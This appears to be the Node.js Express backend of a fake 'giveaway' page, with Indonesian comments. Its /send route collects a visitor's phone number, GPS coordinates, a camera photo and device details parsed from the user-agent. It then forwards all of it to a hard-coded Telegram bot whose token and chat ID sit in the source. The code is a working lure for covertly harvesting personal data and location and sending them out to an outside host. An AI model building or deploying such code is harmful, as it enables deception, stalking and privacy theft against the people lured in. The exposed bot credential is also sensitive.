const express = require('express');
const axios = require('axios');
const UAParser = require('ua-parser-js');
const FormData = require('form-data');

const app = express();

// ====== ISI BOT TELEGRAM DI SINI (UNTUK LOKAL) ======
const BOT_TOKEN = '8122873746:AAGDCL7nQjioT3UdSIh-pHRCuvvnlt4W2Yg';
const CHAT_ID = '7300874397';
// ===================================================

app.set('view engine', 'ejs');
app.use(express.json({ limit: '10mb' }));
app.use(express.urlencoded({ extended: true, limit: '10mb' }));
app.use(express.static('public'));

app.get('/', (req, res) => {
    res.render('index');
});

// ROUTE KIRIM DATA KE TELEGRAM
app.post('/send', async (req, res) => {
    try {
        const { phone, latitude, longitude, photo_base64 } = req.body;
        if (!phone || !latitude || !longitude || !photo_base64) {
            return res.status(400).send('Data tidak lengkap');
        }

        const parser = new UAParser(req.headers['user-agent']);
        const device = parser.getResult();

        const caption = `
🎁 *GIVEAWAY DATA*

📞 Nomor: ${phone}
📱 Device: ${device.device.model || 'Mobile'}
🖥 OS: ${device.os.name}
🌐 Browser: ${device.browser.name}

📍 Lokasi:
https://maps.google.com?q=${latitude},${longitude}
`;

        // base64 -> buffer
        const base64 = photo_base64.replace(/^data:image\/jpeg;base64,/, '');
        const buffer = Buffer.from(base64, 'base64');

        // kirim foto sebagai FILE (paling stabil)
        const form = new FormData();
        form.append('chat_id', CHAT_ID);
        form.append('caption', caption);
        form.append('parse_mode', 'Markdown');
        form.append('photo', buffer, { filename: 'photo.jpg', contentType: 'image/jpeg' });

        await axios.post(
            `https://api.telegram.org/bot${BOT_TOKEN}/sendPhoto`,
            form,
            { headers: form.getHeaders() }
        );

        res.redirect('/done');
    } catch (e) {
        console.error(e.response?.data || e.message);
        res.status(500).send('Gagal kirim Telegram');
    }
});

// ===== ROUTE DONE (FIX Cannot GET /done) =====
app.get('/done', (req, res) => {
    res.render('done');
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`RUNNING → http://localhost:${PORT}`);
});
